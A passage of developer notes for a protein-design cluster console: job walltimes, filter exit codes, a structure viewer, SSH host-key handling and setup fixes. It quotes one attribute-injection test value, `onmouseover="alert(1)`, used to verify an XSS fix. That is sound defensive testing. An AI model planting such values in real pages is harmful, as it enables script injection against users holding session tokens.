backbones and designed 2 sequences of 223 residues each in 1.1 s of CPU, chain A fixed, chain B
designed. ESMFold2 then gave ipTM 0.40, 0.73 and 0.50 on three of the four, which is above the
range this predictor had shown here before and still not evidence of anything: the preset says so
itself in the console, and the AF3 comparison above is why.

**`alphafast` in a chain**, 14 min including its MSA, one design, AF3-format input built inside the
job from the kept backbone rather than from a target file: ipTM 0.30, pTM 0.70, no clash.

### The defect that only a finished funnel could show: FAILED for finding nothing
opt_v2 ends on `filter_structures`. The gate read its one structure, found ipTM 0.30 against
opt_v2's own 0.70, wrote the report, printed the drop line, and exited 1 saying "nothing passed the
gate, so the next stage has no input". There was no next stage. SLURM showed **FAILED** for the
ordinary outcome of a funnel, which is the outcome a funnel has most of the time.

The exit code of a filter is not a verdict on the designs. It exists to stop whatever was going to
read the survivors, and only the chain knows whether anything was. So the chain is what says it:
`chain.wire` sets `fail_if_empty` on a filter another stage names as a parent, and nothing else
sets it. A filter nobody waits on reports what it found and exits 0:

    NOTE: nothing passed the gate.
      the report lists every structure with its numbers; lower the thresholds or ...
    == finished rc=0

Same work, same report, same drop line, different claim about whether something went wrong.
Re-run of that exact stage on 2026-11-22: job 62436044, COMPLETED. The rule is one rule for all
four filters, and two things are deliberately NOT part of it: an empty INPUT directory is still an
error (nothing to do is not the same as nothing passing), and `combine_targets` still ends every
chain it is in, which `followers("combine_targets") == []` now pins rather than assumes.

A badge that lies about the ordinary case is a badge nobody reads, and that is the whole cost here:
every real opt_v2 run that finds no binder would have come back FAILED.

## Walltime per tool, and --cpus (2026-11-22)
Every job asked for the profile's `slurm.time`, which is one number for 27 tools, so a four minute
rfd3 reserved twelve hours on an a6000. That is not wasted compute (SLURM bills what you use) but
it is a worse queue position: the scheduler backfills short jobs into gaps a twelve hour
reservation cannot fit in, so every small job waited for a slot sized for the largest imaginable
one.

`registry.WALLTIME` now carries a number per tool, each the measured smoke time with a real
campaign's worth of room on top. They are deliberately loose, because the two mistakes are not
symmetric: a lost slot costs minutes, and a walltime that kills a job at 95% costs the run.
Precedence, loosest first:

1. the profile's `slurm` / `cpu_slurm` block, still the fallback for a tool with no number;
2. `registry.WALLTIME[tool]`, what this kit measured;
3. `tools.<tool>.time` in `cluster_profile.json`, a site's own correction;
4. `--time` on the command line, because the person typing it knows what they are about to run.

`run` and `plan` also take `--cpus N` now. They could already override partition, gres, mem and
time, so a tool that wanted 16 threads was the one case that needed an edit to the shared profile.
It is not `--cpu`: that switch moves the whole job to the `cpu_slurm` block and drops the GPU,
which is a different decision. The flags live in one table, `launch.SLURM_FLAGS`, and the parser is
now `launch.build_parser()`, so a test can ask what the CLI takes instead of running it.

Pinned by `tests/unit/test_submit.py::WalltimeTests`, and the 52 sbatch snapshots moved by exactly
one line each.

## The AND-gate's fail_if_empty is inert on purpose (2026-11-22)
`combine_targets` is in `chain.STOPS_THE_CHAIN_WHEN_EMPTY` for what it does: it writes a directory
of survivors, so a stage reading it would start on nothing. But `followers("combine_targets")` is
empty, no legal chain puts a stage after the gate, and `wire` therefore never sets the flag for it.
Passing `fail_if_empty=true` by hand works today. The parameter's own description and the comment
on the tuple now say this, because inert code that does not say it is inert reads as broken, and
the next person to check it spends an afternoon looking for a bug in a missing link.

## The structure viewer serves both panels (2026-11-22)
Picking hotspots off the target was only possible on the New run tab, against ONE tool's
parameters. The brief is where hotspots are written once for every generator, so it was the one
place the picker was missing, and the brief fields had been declaring the roles it keys off
(`structure`, `hotspots`, `resrange`, `chain` in `plain/brief.py`) since they were written.

The two panels differ only in where the fields are declared and where the values live, so the
difference is one object, `S.vctx`, and not a second viewer:

| | New run | Pipeline |
|---|---|---|
| fields | `S.schema.tools[S.newTool].params` | `S.d.fields` (the brief) |
| values | `S.values` | `S.d.brief` |
| box | `#nview` | `#dview` |
| a write also | opens the advanced fold | voids the plan, as typing does |

Everything else is shared, the element ids inside the box included, which is what lets one set of
handlers serve both. In the brief the clickable targets are `hotspots` and `target_range`, and
`target_range` is the field that makes the hotspot numbers survive a generator that renumbers, so
picking a range and picking hotspots in the same panel is the point rather than a convenience.

Two things learned building it:
- **A re-render must not throw the structure away.** The Pipeline tab re-renders after every
  keystroke in a step's parameters (a step's description is built from them), so the first version
  reloaded the target over SSH on every keystroke. The panel is now rebuilt only when its SHAPE
  changes: which panel, and which fields a click can write into. The path is deliberately not part
  of that, because loading is a button on purpose.
- **Both directions, or neither.** The panel's own text says "every field stays editable by hand,
  and the two directions stay in step". `onFormChange` did that for the New run form;
  `onPipelineChange` recorded the value and left the old residues drawn, which is worse than no
  picture: a stale drawing of a residue list is a drawing of the wrong residues. `briefToViewer`
  is the brief's half.

That known limit is fixed (2026-11-22): a structure read once is kept in `S.vmemo`, keyed by
PATH rather than by panel, because it is the same file in either one, so switching tabs or
switching tools draws it again for free. The worry that held it back, showing a stale file, is
answered by the division rather than by not caching: a rebuilt panel restores what was on screen
and `Load structure` always goes back to disk. Both paths end in one `showStructure`, so a fresh
read and a restored one cannot drift apart.

Verified in the browser against the real cluster on 2026-11-22: LOV2 read from `/hpc/...` by the
console, a click on the cartoon wrote `A488` into the brief's `hotspots`, and typing
`A522,A529,A536` and `403-546` by hand drew all three hotspots red with the range in orange.

## The Configs tab: the settings, decoupled from the tool (2026-11-23)

The wizard asks for the configuration ONCE, in its own tab, and the form reshapes itself when you
pick a different file. That shape came from one sentence of the person asking for it: the settings
must adapt to the tool selected **without losing what was already set**. So the tab does not belong
to a tool and nothing is keyed by one. Five read-only-ish routes, all gated on `up_base` exactly
like `/api/files` and `/api/target/fetch`, because the only thing any of them writes is a file on
THIS machine:

    GET  /api/config/catalogue        every (tool, param) with a builder, and the shared fields
    POST /api/config/form            the fields and the layered values for one file
    POST /api/config/load            a file you already have, opened filled in
    POST /api/config/build           writes it into staging and answers with the TEXT
    GET  /api/config/saved           the ones you saved by name, in `uploads/configs/`

They are called **saved configs**, not presets: `plain/presets.py` already exists and means a whole
pipeline. Build a bc2 campaign once, save it as `bulk30`, and the next arm starts from it and
changes two fields.

`/api/config/build` ends by READING THE FILE BACK rather than reporting the text it just built,
which is not pedantry: `fill_profile_paths` resolves `{runs_base}` INSIDE the written file after
writing, so the text built a moment earlier is not the text the job gets. The kit's rule is that
nothing is used before it has been shown, and showing the pre-substitution version would break it.

### Three defects that only using it could find

All three were the same mistake in different clothes, and all three are now pinned by tests:

1. **The second target row was lost** when a bc2 config was closed and reopened, because opening one
   reset the form. That is precisely the thing the tab exists not to do. Fixed with `S.c.vals`, a
   per-file memory of what was typed.
2. **Recording the server's layered answer turned every default into a sticky override.** The page
   wrote the whole answer back into its own store, so the next request arrived with the stale
   default `max_trajectories: 40` sitting on top of the shared `250`, and the layering silently
   inverted. `S.c.vals` now holds ONLY what a person typed on that file.
3. **The same echo made the layering a no-op from the second request onwards.** Same cause, other
   end: `configFormBody` sent `S.c.form.values` back. Pinned by
   `test_a_value_typed_on_the_file_wins_over_the_shared_setting`, which fails if the precedence
   flattens again.

`S.c.unbrief` had the same shape of bug (it was global, so unbriefing a field on one file unbriefed
it everywhere) and is now keyed `"<file>|<field>"`.

### The one thing the derived builder made untrusted

A field name used to come only from this repo's source, so `id="' + id + '"` in `fieldHTML` was
harmless. The derived builder makes one KEY OF A JSON FILE into a field name, and that file can come
from a shared cluster directory, so the name now reaches `id=` and `for=` as untrusted content. The
page holds the session token, which authorises `POST /api/runs`, so an injected handler would not be
cosmetic. Flagged by the automated review as a new data flow to a pre-existing unescaped sink, which
is exactly what it was.

Fixed in both halves: `esc()` on every attribute write of `id` (`esc` covers `& < > " '`, so it
closes the break-out), and `plain/configs.py` refuses such a key server side. Verified live, not
only by test: a config whose key is `x" onmouseover="alert(1)` is refused with 400 naming the key,
and calling `fieldHTML` with that name directly produces an element whose `onmouseover` attribute is
`null`, that is, the text arrived as data. `test_a_field_name_never_reaches_an_attribute_unescaped`
scans the function rather than counting the five sites that existed, since a sixth added later is
the one nobody would remember.

A note on what was NOT changed. The five `querySelector('[data-pickmsg="' + name + '"]')` style
lookups are CSS selectors, not markup: a quote there throws or selects nothing, it does not execute.
The key guard makes them unreachable from a config file. The other raw interpolations in the page
were each checked: `KINDS` and `["partition","gres","time","mem"]` are literal arrays in the page,
and the rest are booleans, integers or ids the page built itself.

### What the tab shares rather than copies

The file picker had been written out three times by the time there were three panels, so it is one
function now (`pickClick`, `doPickFile`, `buildClick`), and `#nform`, `#view-pipeline` and
`#view-configs` are three lines each. `test_server.py` reads this off the call sites instead of
quoting them: `test_no_two_forms_share_one_namespace` parses every `fieldHTML(...)` call and requires
the map from value store to namespace to be one to one, and the accession fetch test names the three
panels rather than counting two. A literal that has to be edited when a tab is added is a literal
that gets forgotten, which is exactly how these three tests broke.

One real defect fell out of making them derived: **the Configs tab wrote brief fields and left the
old residues drawn.** The Pipeline tab's half of that (`briefToViewer`) had been written, the
Configs tab's had not, and the test only ever checked the first handler it found in the file. A
stale drawing of a residue list is a drawing of the WRONG residues. Both handlers call it now and
the test checks every handler that writes a brief field.

## The second machine could not connect, and it was not the key (2026-12-08)

The wizard created the key correctly, the person registered it at the Duke portal and got the
confirmation mail, and the connection test still said no, three times, each time followed by the
wizard telling them to go register the key again. The message was `Host key verification failed`.

That is ssh refusing to talk to a host it does not RECOGNISE, and it happens before any key is
offered. Every ssh call in this kit passes `-o BatchMode=yes` (`setup.py:91`, `plain/core.py:28`),
BatchMode cannot ask *"are you sure you want to continue connecting (yes/no)?"*, and **nothing in
the kit ever wrote `~/.ssh/known_hosts`**. So a machine that had never ssh'd to the login node by
hand could not be set up at all. The first machine only worked because an interactive ssh had
written that entry on 2026-06-30, months before any of this code existed.

Two halves to the fix, and the second one matters as much as the first:

- `learn_host_key(host)` runs BEFORE the key is tested. It asks `ssh-keygen -F` (not a text search:
  `known_hosts` may be hashed, and `-F` exits 0 either way, so the answer is whether it printed a
  key line), fetches with `ssh-keyscan` and compares every fingerprint against `HOST_KEYS`, three
  fingerprints measured on 2026-12-08 from three scans that agreed with each other and with this
  machine's own `known_hosts`. Appended, never written over. `StrictHostKeyChecking=accept-new`
  would have been one option instead of fifty lines, and it is deliberately NOT used: a fresh
  machine has no trust anchor of its own, so `accept-new` trusts whatever answered, while a
  fingerprint that arrived over git from a machine that had been connecting for months can be
  CHECKED. A key that does not match asks, defaulting to no, and says that OIT rotating the key and
  something answering in its place look identical from here.
- **The failure is classified before the portal instructions are printed.** A host-key failure now
  stops with what it is and names `ssh-keygen -R`. Sending someone to the key portal for this is
  sending them to do the one thing that cannot help, and the old code did it three times per run.

Pinned by `tests/unit/test_setup_wizard.py::HostKeyTests`, 7 tests: that BatchMode is still what
makes this necessary, that the learning happens before the loop and the classification before the
portal, that the shipped fingerprints are the right shape, that `ssh-keyscan` is in the step-1 tool
check (it is a separate executable from `ssh`), that `known_hosts` is opened `"a"` and never `"w"`,
and one behavioural test that writes into a home with no `.ssh` directory at all.

The `cluster-ssh-setup` skill had the same gap and gained the same step.

### And then the window closed, twice, taking the diagnosis with it
"agora depois desse erro ele fecha", and then "quando eu dou enter ele so fecha". Every failing path
in `Plain Console.bat` ends in `pause`, and `pause` reads ONE key from the console buffer: a key
typed while the setup was still running is already sitting in it, so pause returns at once and the
window closes with the error still on screen. Nothing was left to send anyone, which is why two
reports in a row were a closed window and no text.

So `setup.py` now writes `setup.log` (kit root, git-ignored) and does not depend on the window:
every line it says, every question with the answer given, the return code and the output tail of
every local command and every ssh call (`outcome`, logged and not printed, since most of it is noise
on screen and all of it is what a failure needs), a header per run with the time, the interpreter,
the machine and **the kit's own commit** so "did you pull?" is answered by the file, and a traceback
written BEFORE it is printed, because printing first is exactly how it gets lost. A log that cannot
be written is ignored: it is a diagnostic, and a read-only folder must not be what stops someone
setting up. The launcher names the file on the way out.

Pinned by `TranscriptTests`, 6 tests.

### What the log then said, and the two things it found
`ssh-keyscan` came back EMPTY, and the only thing the wizard could say was "connect the Duke VPN".
That is one of three possible causes and the wrong advice for the other two, so `reach(host)` now
asks the plain network first, in stdlib: a name that does not resolve is this machine's DNS and
nothing was even looked up; a name that resolves and a port 22 that does not open is the VPN (or a
home or guest network that blocks ssh outright); and a port that DOES open while keyscan gets
nothing is neither, and says so instead of sending someone to a VPN that is already on. Measured
from this machine the same day: `dcc-login.oit.duke.edu` is 152.3.103.254 and answers on port 22,
so the cluster was up while the second machine could not reach it. `ReachTests`, 4 tests, with the
network replaced, because a unit suite must not need one.

The second thing the log gave away was the PATH it was running from:
`C:/Users/<user>/Downloads/bd_kit_lab-main/bd_kit_lab-main`. That kit came from GitHub's
"Download ZIP", and the cluster directory is named after the folder (`plain/profile.py:63`), so the
git BRANCH name would have become the directory `push` writes into, with every document about the
kit wrong about where its code lives. `profile.py`'s own docstring says why that is not cosmetic:
two copies that disagree about their directory is how `bd_dualgate` came to run `bd_dualrfd4`'s
entrypoint. Step 5 now recognises a `-main` or `-master` folder, explains that the suffix is the
branch and not part of the name, and offers the clean one; a clone is untouched, since its folder
name is already the answer. It also PRINTS the cluster directory, which it never did.
`ZipFolderTests`, 4 tests.

### The zip is a supported way to have this kit, and the documents said otherwise
"eu estou rodando como um usuario, o zip deveria funcionar". Correct, and `START_HERE.md:21` said
**"Clone it, do not download a zip"**, which sends a lab member away from the route that works for
them. Nothing in the kit needs git to run: the only reference outside a comment is `setup.py`'s
`version()`, which tolerates its absence. Checked, rather than assumed, in the order the suspicion
came:

- **Line endings in the zip.** `.gitattributes` has `*.bat text eol=crlf` with a comment saying
  cmd.exe mis-parses a batch file with LF endings, and what is STORED in git is LF (121 lines), so a
  zip looked like the explanation for a window that closed. It is not: `git archive` applies the
  `eol` attribute, and GitHub's own zipball for this repo (fetched and inspected, 193 files) carries
  `Plain Console.bat` with 121 CRLF and 0 bare LF. The `.sh` and `.command` are LF, which is what
  they want.
- **The folder name**, which was real and is handled. A `-main` folder no longer ASKS: `-main` is the
  git branch, the only right answer is the name without it, and someone who has never heard of a
  branch cannot judge the question. It is done and said in one line, with `--repo-dir` still there
  for the rare copy that wants its own directory.
- **`git pull`**, which a zip genuinely cannot do. That is its one real cost, so `START_HERE.md`
  Updating now has both routes and a table of the four things to carry across
  (`cluster_profile.json`, `projects/`, `outputs/`, `uploads/`), says `ui/.venv` is not worth copying
  because the launcher rebuilds it, and the wizard says the same at the end when `version()` reports
  no git checkout.

### The Duke VPN was never required, and the installer said it was
"porque preciso do vpn de duke?" Nothing measured said he did. Checked on this machine the same
day: the only active adapter is Wi-Fi at 192.168.1.185, a private home network with **no VPN
adapter at all**, and `dcc-login.oit.duke.edu` (152.3.103.254) answers on port 22 from it, which is
how every cluster call in these pipelines has been going out. The login node takes ssh from the open
internet.

So "nothing answered" is almost always the OTHER machine or its network, and the three causes `reach`
separates want three different answers: a name that does not resolve is DNS and the VPN is irrelevant
to it; a closed port 22 is a firewall, an antivirus or a guest, hotel or company network, and a phone
hotspot is the quickest way to tell which; a port that opens while keyscan gets nothing is neither.
The VPN gets past a block, which is not the same as being a requirement. Both places that claimed it
were corrected (`reach` and step 3's "did not answer at all"), the skill's troubleshooting entry with
them, and `test_it_never_claims_the_vpn_is_required` fails if the sentence comes back.

Worth keeping as a habit, since it happened twice in one day: the first fix for the second machine
was aimed at `setup.py`'s missing `mkdir`, which already existed, and this advice was aimed at a VPN
that was never needed. Both were plausible and neither was measured. The things that actually broke
(`BatchMode` with no `known_hosts`, a window that eats its own `pause`) only turned up in output.

### Two identical-looking transcripts were two different copies
The third report from the second machine was the same text as the second one, and the giveaway was
in it: `ssh-keyscan -T 10` and "If you are off campus, connect the Duke VPN", both already removed.
It was a zip downloaded before the fixes. Nothing in the folder could say so, because **a zip has no
git in it**, and the log header said "not a git checkout", which is true and useless.

`KIT_VERSION` holds `$Format:%H %cs$` and `.gitattributes` marks it `export-subst`, so `git archive`
(and with it GitHub's Download ZIP) replaces it with the real commit and date, while a clone keeps
the placeholder and uses `git log`. Verified against the real artifact, not the attribute: the
zipball fetched after the push carries `cf1538b9... 2026-12-08`, and that same zip has neither `-T 10`
nor the VPN sentence. Step 1 prints it as `kit <commit> <date> (clone|zip)`, on SCREEN, because the
log header is the file nobody opens until something breaks.

`-T 10` was itself a defect, and his own two outputs are the proof: `Host key verification failed`
means ssh reached the login node, so the port was open, while a probe that gave up in 10 seconds
reported no answer at all. Both the keyscan and the socket probe now use `WAIT = 20`, the same as
every `ConnectTimeout=20` in the kit. A probe must never be stricter than the thing it is probing for.

### macOS (2026-12-08, reported with no message yet)
"O instalador nao funcionou em dispoitivos apple". Three things about that path were checkable from
here and are now handled; which one it was is still unknown, so this is not called a diagnosis.

- **Gatekeeper refuses the first double-click of `plain-console.command`, every time.** Anything
  downloaded carries a quarantine flag, so macOS says "cannot be opened because it is from an
  unidentified developer" / "Apple could not verify...". Nothing in the kit or the documents
  mentioned it, and a person who is not told concludes the installer is broken. `START_HERE.md` now
  gives both ways past it: right-click, Open (or Privacy & Security, Open Anyway), or `bash
  plain-console.sh` in Terminal, which is not a Gatekeeper event at all. A clone carries no
  quarantine flag, so none of it applies to one.
- **`plain-console.command` no longer `exec`s the `.sh` directly**, it runs `bash ./plain-console.sh`.
  The executable bit is a property of the file system: GitHub's zip does carry 100755 for both
  (checked in the artifact), but a USB copy, another unarchiver or a synced share can drop it, and
  then `exec` is "Permission denied" while `bash` runs the same file perfectly. The wrapper still
  needs its own bit, since Finder is what launches it, and `chmod +x` is in the document for that.
- **macOS answers `command -v python3` whether or not a Python is behind it.** `/usr/bin/python3` is a
  stub that fails until Apple's command line tools are installed, so "No Python 3.9 or newer was
  found" is bewildering on a machine where `python3` is on PATH. The launcher now names that case on
  Darwin and offers `xcode-select --install` or python.org.

`MacOSTests`, 4 tests, one of them reading the git index so the executable bit that puts the launchers
in the zip cannot be lost quietly.

Suite after all of this: 585 tests, `skipped 0`. 598 after onsite mode, below.

## Standard workflow for a new design problem
1. Clarify target, goal, what already exists (structure? hotspots? length range?). Fetch the sequence from UniProt, the structure
   from the PDB or a prediction; trim to the domain; record both in `projects/<name>/`.
2. `python launch.py recommend binder` (or `motif_scaffold`, `redesign`, `screening`, `complex_validation`, `monomer`).
3. `python launch.py run <tool> -p ...` as a dry run; read the script with the person; adjust.
4. `python plain_api.py queue`, then submit with `--submit` after the go-ahead. Record the run id in `projects/<name>/LOG.md`.
5. Follow with `plain_api.py runs`, `log <run_id>`, `outputs <run_id>`.
6. `fetch` only what is needed (`--only "*.csv"`), parse locally, validate with an independent predictor, and write the result
   and your reading of it in `LOG.md` so the next session can resume.

## Tests and checks (no cluster)
`ui/.venv/Scripts/python tests/run_tests.py --strict` (`ui/.venv/bin/python` on macOS and Linux) is the real one: it
must end with `skipped 0`. With the system Python the console's tests skip and `unittest` still says OK, which is
exactly the trap this runner exists to close. Plain discovery still works for a quick loop:
`python -m unittest discover -s tests/unit -v`;
`python -m unittest optimization.tests.test_optimization`;
`python -m py_compile launch.py plain_api.py plain/*.py`. After you edit anything in `plain/`, the golden sbatch snapshots in
`tests/snapshots/` fail on any unintended change; update them only for an intended change and review the diff like code.

Those snapshots are also the link back to the smoke tests. The kit is a copy of the lab's toolbox with the
unshippable paths anonymised, so "the kit submits what the smoke-tested toolbox submitted" would otherwise be
an assumption. It was checked on 2026-11-19 by comparing the two `tests/snapshots/` folders file by file: 45 of
the 48 rendered sbatch scripts are byte-identical to the toolbox's, and the other 3 (`protonpotts__basic`,
`protonpotts_design__basic`, `pyrosetta__basic`) differ in exactly one line each, the `OTHERGROUP` stand-in for
another NetID in `HBPLUS_PATH` and in the pyrosetta interpreter path. `plain/adapters.py` differs by 34 lines,
all of them the `_tpath` refusal and `LOCAL_BIN_EXE`. Re-run that comparison after any change to `plain/`, from
a machine that has both folders; it cannot be a test here, because the kit does not ship the toolbox.

Adding or changing a tool parameter: `test_schema.py` parses `adapters.py` for every `p.get("x")`, `p["x"]` and
`_req(p, "x", ...)`, following the helpers an adapter calls, and requires `plain/schema.py` and `registry.params` to
describe exactly that set. So a new parameter fails the suite until all three agree. That is deliberate: a parameter an
adapter reads but the catalogue does not mention is invisible in a generated form, and that was true of 45 parameters
across 13 tools before the schema existed. A parameter reachable only through a branch another tool takes goes in `UNREACHABLE` in the
test, with the reason.

The structure viewer is driven by `role` in the schema, never by parameter names: `role="structure"` is the file to draw,
`role="hotspots"` the field a clicked residue goes into, `role="contigs"`/`"segments"`/`"resrange"`/`"chain"`/`"chains"`
the fields a two-click range goes into. Each carries a `syntax`, because rfd1 spells a residue list `[A30,A33]` and a
contig `[A1-100/0 60-80]`, while rfd4 spells them `A56,A115` and `A17-60,A70-131`. Writing one tool's spelling into
another's field would produce a job that runs and silently ignores the field, so `syntax` is per parameter and
`test_structure.py` requires every written field to declare one (and at most one field per role per tool, since the page
takes the first). Residue numbers shown are the input file's own, the same numbering the adapter passes on; nothing
renumbers. 3Dmol.js 2.4.2 is vendored at `ui/static/vendor/3Dmol-min.js` and served by the `/vendor/{name}` route, with
cdnjs only as a fallback, so a machine with no internet works; the rest of the page does not depend on it.

The preflight (`launch.py plan`, `POST /api/runs/plan`) reads and never writes. Everything it asks the cluster goes in
one `bash -s` script of `stat`, `ls`, `df`, `squeue` and `sinfo`, sent through `ReadOnlyTransport`, and a test asserts
that script survives that transport, so a future `>` fails in the suite instead of in front of a user. Three rules it
follows and that must not be relaxed:

- A check that could not be made is `unknown`, never `pass`. `api.health` cannot tell "the check said nothing" from
  "every path is missing" (both leave paths UNCHECKED), so a verdict nobody gave does not refuse a run either.
- Numbers come from the cluster or they are absent. The walltime estimate is the reservation (`--time` x GPUs), and the
  comparison beside it is the median Elapsed of this user's own finished runs of that tool, from `sacct`. With no
  history it says so. There is no hardcoded table of how long a tool takes.
- Ask Slurm with `%` codes and a delimiter, never fixed-width `-O` fields. On this cluster (25.11) a narrow
  `sinfo -O NodeHost:18` runs the node name into the next column with no separator, and an invalid `squeue -O` field
  name is dropped from the output with exit code 0. Both produce a confident wrong answer.

The `plan_token` is the sha256 of the rendered script, and the script contains the run id, so a token is only valid for
the run id it was issued with. Any change to any field voids it in the page, and `POST /api/runs` re-renders from the
STORED parameters and compares before sending, so what goes to the cluster is the version that was reviewed. The
console can only submit if it was given a `Writer`; `ui/server.py --read-only` does not build one and that route then
answers 403. Validated live on 2026-11-18 with one `mpnn` job (62110609, partition `common`, COMPLETED in 9 s): the
sha256 of `job.sbatch` on the cluster was byte for byte the `plan_token` the page had shown.

`audit.log` (kit root, git-ignored) is a record of REAL submissions, so anything that submits in a test must be given
its own path (`create_app(..., audit_log=...)`, `submit(..., log=...)`). The first version had no such parameter and
the suite filled the real log with jobs that never existed; a test now asserts a full run leaves it untouched.
`outputs/` is the same class of thing one level down: a test that downloads must be handed its own folder
(`create_app(..., outputs_dir=...)`, `outputs.fetch(..., dest=...)`), and a test asserts the kit's `outputs/` is
untouched by the suite. Anything new that writes inside the kit gets a parameter like these two, from the start.

### Getting the outputs back
A run's files are listed with ONE `find ... -printf` through the read-only transport, with size, mtime and a kind
guessed from the suffix (structure, sequence, metrics, log, other). Two refusals in `plain/outputs.py` carry the
weight and must not be loosened:

- **A path that is not in the listing this server produced is refused.** The page sends paths back, so without that
  check a download button is a way to read any file the account can read. Not a prefix test: the exact relative paths
  from the listing, under that run's `out/`.
- **A total over 200 MB needs an explicit yes.** A design run's `out/` is routinely gigabytes, and a console that
  silently starts copying all of it over a home connection is one nobody uses twice. The page shows the size and the
  limit and offers the download again; it never resends by itself.

What came down is parsed locally by `plain/metrics.py`, which never calls the cluster, so a wrong parser costs a
re-read and nothing else. It keeps record 0 of a ProteinMPNN FASTA (the backbone's own sequence, what `seq_recovery`
is measured against) flagged `input` instead of dropping it, and keeps a monomer's `iptm` as null rather than 0, since
0 would rank a monomer above a complex. A file whose format it does not know is counted as skipped, never guessed at.

Cancel asks `squeue -h -j <id> -u <me>` first and acts only on a row that comes back: asking for a job id alone would
happily describe, and then cancel, somebody else's job. "Already finished" and "not yours" are therefore the same
refusal from outside, which is correct, since both mean this user cannot cancel that id now. Re-run reads the
`plain.json` that submit writes into the run directory before it calls sbatch; a run that has none (older runs, or
`launch.py run --submit`) says so rather than reconstructing parameters out of the rendered shell lines.

Note a duplication: `plain_api.py outputs|fetch` is the older CLI version of the same two operations, with its own
shape (`--only` patterns, `--max-mb`). The GUI does not use it, and `plain/outputs.py` is what the API routes call.
Changing one does not change the other.

### When a tool will not run
`health` says WHAT is wrong (`blocked`, `missing`, `no_profile`, `unwired`, with the paths that failed). That is a
diagnosis, and for anyone who did not build this kit it is a dead end. `plain/advice.py` turns it into a cause, an
action and the alternatives, and `health` attaches it to every tool, so the Tools screen, the New run form and the
preflight print the same words instead of three versions of them.

It is built from three sources that must stay apart:
- the failure statuses, which give the cause in words ("its virtual environment exists, but a directory on the way
  to it is closed to your account");
- the cluster, which gives the owner: the health script's `whose` helper walks up from a failed path until
  something can still be seen and prints that directory and its owner, because the first directory you cannot
  enter is where the permission stops. It runs only for a path that already failed;
- `registry.ACCESS`, which carries what the cluster cannot know: the install job (`maintenance/*.sbatch`, in the
  lab's toolbox copy, deliberately NOT in this kit, since an install is a compute-node job run by whoever owns
  the directory), the one case the user can fix alone (`setup-bin`, for mmseqs/cd-hit/seqkit), and whose install
  it is (lab, another group, an OIT module).
The alternatives are neither: they are the tools that came back `ok` in that same health run, in the same category
or sharing a `best_for`, so they cannot go stale and never offer a tool that is itself broken.

Two rules. **Never invent an action**: a tool with no ACCESS entry and no discoverable owner gets the generic
action for its status, which is still true, while a made-up install command sends someone to run a job that does
not exist. **Never write a second version of it**: a test fails if the page starts producing advice of its own.

A tool is judged by the file its job actually runs. For `mmseqs2`, `cdhit` and `seqkit` that is the COPY under
`runs.local_bin_dir` which `setup-bin` makes, not the shared original: the original is readable (so it passed) but
deliberately has no execute bit, and a live rehearsal on 2026-11-19 had `health` reporting `seqkit ok` while the job
died with "No such file or directory". `adapters.LOCAL_BIN_EXE` is the one place that mapping lives, used by both the
adapters and `api.profile_paths`, and the missing copy now reports `missing` with the `setup-bin` self-fix.

One thing this exposed and that is now pinned: `health` keys its verdicts by path, and 13 paths in the real
profile belong to two tools, so one `OK` can overwrite another tool's failure for the same path. That is safe only
because the check kind comes from the profile KEY, not from the tool. `test_no_path_is_checked_two_different_ways`
fails if a future tool breaks that.

### Paths the kit does not ship
Two installs belong to other people: the HBPLUS build and the PyRosetta conda env. Their paths run through that
person's own directory, so the path carries their NetID, and this kit is cloned by colleagues. They ship as an
EMPTY STRING, which is a marker, not a typo: `health` reports the tool `missing` with an `UNSET` problem and the
advice says to ask the lab and names the profile key to put the answer in, while the adapter raises `KeyError`
rather than render. That refusal is the point. An empty `env_path` rendered naively becomes `/bin/python`, which
exists on the cluster, so the job would run under the wrong interpreter and return plausible nonsense.
`tests/unit/test_kit_contents.py` pins both halves, and its first test fails if any shipped file ever contains a
path under another member's directory again.

## Onsite mode: the console served from the cluster (2026-12-08)

"tem alguma forma de eu nao precisar de um instalador, rodar tudo em um navegador?" The honest answer
in two parts.

**A browser cannot speak ssh.** A web page has no raw TCP, so there is no version of this where the
browser talks to Slurm directly. Anything that appears to has a server doing the ssh, and that server
runs somewhere. The one place that needs no ssh at all is the cluster, so `--onsite` runs the console
there and the laptop needs only `ssh` (built into Windows 10 and later, and into macOS) and a browser.

**It moves installation, it does not remove it,** and the document says so in its first paragraph.
The kit and a venv still have to exist on the cluster. What goes away is everything that actually
broke this week: no Python version to find, no venv to build, no `pip`, no Gatekeeper prompt, no
`.bat` that closes before the error can be read, no `known_hosts` to learn. What stays is registering
the key at the Duke portal, which needs a NetID password and a Duo approval and which no installer
can ever do.

### What the wiring is, and what it is not

`ui/server.py` already built all three seams in exactly one `if/else` and handed them to
`create_app` as arguments, so `--onsite` is a third branch and **not one route changed**. The engine
side is `plain/onsite.py`, vendored from bd_core; read bd_core's CLAUDE.md for the three-seam
measurement, the no-Slurm guard and the four details behind it.

**The CONSOLE is covered and the CLI is not,** which is worth knowing before anyone expects
`launch.py census` to work on the cluster without a key. Every route reads through the transport it
was handed, so swapping that transport covers all of them at once. `launch.py` does not: it calls
`core.ssh` and `core.scp_up` DIRECTLY in 9 places (and `optimization/backends/plain.py` in one), so
run on the cluster it still ssh's to the login node it is already sitting on. That works today, as
long as the key is set up, and it is merely wasteful rather than broken. Routing those 9 through a
Writer would be the fix and it touches the submit path, so it is a change of its own.
`test_the_cli_still_goes_over_ssh_and_that_is_known` records the count so this is found by reading
the suite rather than by being surprised by it.

Left alone on purpose, and `NotChangedTests` fails if any of it is relaxed:

- `uvicorn.run(..., host="127.0.0.1")`, the `bad_host` middleware, and `compare_digest` on the
  session token. `ssh -L 8765:localhost:8765` needs **none** of them loosened: the browser connects
  to the laptop's loopback, the tunnel exits on the cluster's loopback, so the `Host` header is a
  loopback name at both ends. Serving the port to the network is a separate decision with its own
  exposure and is not implied by running the code on the cluster.
- The read-only transport still wraps the local one. The allowlist and the deny-regex do not care
  what they wrap, so this mode does not get a weaker read path, which matters more here than over
  ssh: a stray write would land on the real filesystem with no scp and no sbatch in the way.
- `--read-only` still means no staging directory. The onsite branch has its own copy of that line, so
  it had its own chance to get it wrong, and a test reads that branch specifically.

`/api/me` reports `onsite`, a flag and not a guess from the transport's type, for the same reason
`demo` is: a console answering about the wrong machine without saying so is the one way this could
mislead somebody. `--onsite --demo` is refused in words rather than by an argparse mutually-exclusive
group, because "not allowed with argument" does not say why.

### Two refusals that are sentences, because of what this week cost

A guard that fires correctly and arrives as a stack trace is a guard nobody reads, and three attempts
on the second machine went that way. Both onsite refusals now exit through `ap.error`:

    server.py: error: onsite mode found no Slurm on this machine (looked for squeue, sinfo on PATH),
    so it is almost certainly not running on the cluster. Every read would then answer about THIS
